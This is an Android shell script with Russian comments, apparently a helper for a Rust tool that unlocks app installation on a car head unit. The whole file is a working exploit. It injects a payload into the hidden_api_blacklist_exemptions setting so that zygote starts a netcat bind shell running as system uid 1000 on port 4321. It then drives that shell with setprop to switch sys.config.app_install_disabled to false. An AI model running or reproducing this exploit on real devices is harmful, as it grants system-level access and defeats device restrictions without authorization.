#!/system/bin/sh
# Подготовка, которую подтверждает карточка «Подготовка к установке».
#
# Здесь только то, для чего на ГУ нужна оболочка: записать payload в настройку
# и поговорить с поднятой по ней оболочкой, чтобы записать свойство. Зачистка —
# две команды `settings`, и делает их программа, а не этот файл.
#
# Имя настройки, имя свойства, значение и порт написаны словами, а не
# подставляет их программа. Это умышленно: файл читают на машине, и «4321»
# должно быть видно там, где его используют, а не в константе Rust. Тест
# the_file_carries_the_values_the_program_uses держит эти слова равными
# константам unlock.rs.

# Записать payload в настройку, значение которой zygote читает как список
# аргументов. Одинарные кавычки: внутри ( ; -> и переносы строк. Вторая строка
# — количество аргументов, и оно считает и --invoke-with, и команду после него.
settings put global hidden_api_blacklist_exemptions 'LClass1;->method1(
10
--runtime-args
--setuid=1000
--setgid=1000
--runtime-flags=2049
--mount-external-full
--setgroups=3003
--nice-name=runnetcat
--seinfo=platform:targetSdkVersion=30:complete
--invoke-with
toybox nc -s 127.0.0.1 -p 4321 -L /system/bin/sh -l;
'

# Дать zygote поднять оболочку от uid 1000 на этом порту.
sleep 2

# Спросить её: id — проверить, что она действительно uid=1000; setprop —
# записать свойство; getprop — прочитать его обратно; exit — закрыть соединение.
# -w 10 ограничивает ожидание десятью секундами вместо бесконечности.
printf 'id\nsetprop sys.config.app_install_disabled false\ngetprop sys.config.app_install_disabled\nexit\n' \
  | toybox nc -w 10 127.0.0.1 4321

# Дать свойству устаканиться перед чтением.
sleep 1

# Если свойство не переключилось — назвать причину: она нужна программе,
# потому что из одного кода возврата непонятно, кто не ответил.
if [ "$(getprop sys.config.app_install_disabled)" != "false" ]; then
  echo "note=the system shell on port 4321 failed to switch sys.config.app_install_disabled to false"
fi
# Ответ для сверки: программа перечитает свойство своим getprop.
echo "prop=$(getprop sys.config.app_install_disabled)"